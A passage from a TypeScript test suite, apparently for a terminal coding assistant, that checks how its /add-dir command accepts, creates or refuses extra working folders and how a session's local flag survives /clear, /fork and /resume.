        '~/code cannot be added: it holds this folder. Start Stellarator in ~/code to work there.',
      ],
    ])('/add-dir refuses %s with its line', async (_name, make, folder, line) => {
      const app = join(person, 'code', 'app')
      await mkdir(join(app, 'src'), { recursive: true })
      await make()
      const store = await real({ cwd: app })
      store.submit(`/add-dir ${folder}`)
      expect(await lastNotice(store, 1)).toBe(line)
      expect(store.get().card).toBeNull()
    })

    test('/add-dir offers to make a folder that is not there', async () => {
      const store = await real()
      store.submit('/add-dir ~/notes')
      const card = await waitFor(store, (s) => s.card)
      expect(card).toMatchObject({
        kind: 'confirm',
        title: '~/notes is not there. Make it and add it?',
        details: [],
        keys: 'y · n',
        piped: 'Nothing was made: make the folder first.',
      })
      store.answer('no')
      await waitFor(store, (s) => s.card === null)
      expect(existsSync(join(person, 'notes'))).toBe(false)
      store.submit('/add-dir ~/notes')
      await waitFor(store, (s) => s.card?.kind === 'confirm')
      store.answer('once')
      expect((await added(store))[0]).toBe(
        '✓ Added ~/notes. Commands and edits work there as in this folder.',
      )
      expect(existsSync(join(person, 'notes'))).toBe(true)
    })

    test('/add-dir offers to make nothing where the folder would be refused', async () => {
      const store = await real()
      store.submit('/add-dir ~/.config/new')
      expect(await lastNotice(store, 1)).toBe(
        '~/.config/new cannot be added: it is in a hidden folder of your home folder, where programs keep their settings.',
      )
      expect(store.get().card).toBeNull()
      expect(existsSync(join(person, '.config', 'new'))).toBe(false)
    })

    test('/add-dir with no folder says how', async () => {
      const store = await real()
      store.submit('/add-dir')
      expect(await lastNotice(store, 1)).toBe('/add-dir takes a folder: /add-dir ~/code/app')
    })

    test('/add-dir from piped input adds the folder for this run only; from another device it adds none', async () => {
      await mkdir(join(person, 'shared'))
      const piped = await real({ piped: true })
      piped.submit('/add-dir ~/shared')
      await added(piped)
      expect((await openPermissions(home, work)).remembered.folders).toEqual([])

      const { send, bodies } = scripted([[reply('only text')]])
      const remote = await real({ send })
      expect(remote.submitRemote('iPhone', '/add-dir ~/shared')).toBe(true)
      await waitFor(remote, (s) => !s.busy && s.items.some((i) => i.kind === 'receipt'))
      expect(JSON.stringify(bodies[0]?.input)).toContain('/add-dir ~/shared')
      expect(notices(remote.get()).some((l) => l.startsWith('✓ Added'))).toBe(false)
      expect((await openPermissions(home, work)).remembered.folders).toEqual([])
    })
  })
})

test("after /clear and /fork in a --local process the new session's meta is local", async () => {
  const { store, session } = await makeStore(scripted([]).send, { local: true })
  const fresh = await readMeta(session.dir)
  expect(fresh?.local).toBeUndefined()
  store.submit('/clear')
  await lastNotice(store, 1)
  const cleared = (await listSessions({ home, cwd: work })).filter((s) => s.id !== session.id)
  expect(cleared.map((s) => s.local)).toEqual([true])
  expect(store.get().header.local).toBe(true)
  store.submit('/fork')
  await waitFor(store, (s) => s.picker)
  store.pick('here')
  await waitFor(store, (s) => s.header.session !== cleared[0]?.id)
  const forked = store.get().header.session
  expect((await readMeta(join(dirname(session.dir), forked)))?.local).toBe(true)
})

test('header.local follows /resume into a local session and back out', async () => {
  const local = await openSession({ home, cwd: work, local: true })
  await local.close()
  const plain = await openSession({ home, cwd: work })
  await plain.close()
  const { store } = await makeStore(scripted([]).send)
  expect(store.get().header.local).toBeUndefined()
  store.submit('/resume')
  await waitFor(store, (s) => s.picker)
  store.pick(local.id)
  await waitFor(store, (s) => s.header.session === local.id)
  expect(store.get().header.local).toBe(true)
  store.submit('/resume')
  await waitFor(store, (s) => s.picker)
  store.pick(plain.id)
  await waitFor(store, (s) => s.header.session === plain.id)
  expect(store.get().header.local).toBeUndefined()
})
